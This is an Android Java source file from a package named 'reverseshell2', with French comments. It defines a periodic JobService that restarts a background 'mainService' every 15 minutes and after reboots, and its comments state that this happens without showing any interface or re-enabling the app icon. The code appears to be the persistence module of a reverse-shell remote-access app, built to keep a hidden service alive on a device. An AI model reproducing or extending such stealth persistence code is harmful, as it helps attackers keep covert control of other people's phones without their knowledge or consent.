package com.example.reverseshell2;


import android.app.job.JobParameters;
import android.app.job.JobService;
import android.content.Intent;
import android.os.Build;
import android.util.Log;

import androidx.annotation.RequiresApi;
import androidx.core.content.ContextCompat;


/**
 * Job persiste (15 min) : relance mainService sans afficher d'interface et
 * sans reactiver l'icone. Utile apres un redemarrage (les jobs persistants
 * sont re-executes par le systeme) ou si le service a ete tue.
 */
@RequiresApi(api = Build.VERSION_CODES.LOLLIPOP)
public class jobScheduler extends JobService {
    private static final String TAG = "jobSchedulerTest";


    @Override
    public boolean onStartJob(JobParameters jobParameters) {
        Log.d(TAG, "Job started");
        try {
            Intent svc = new Intent(getApplicationContext(), mainService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                ContextCompat.startForegroundService(getApplicationContext(), svc);
            } else {
                startService(svc);
            }
            mainService.scheduleWatchdog(getApplicationContext());
        } catch (Throwable t) {
            Log.e(TAG, "Relance mainService via JobScheduler impossible", t);
        }
        // Travail termine : retour false (pas de jobFinished necessaire).
        return false;
    }

    @Override
    public boolean onStopJob(JobParameters jobParameters) {
        Log.d(TAG, "Job interrupted");
        // true : replanifier le job periodique s'il a ete interrompu.
        return true;
    }
}
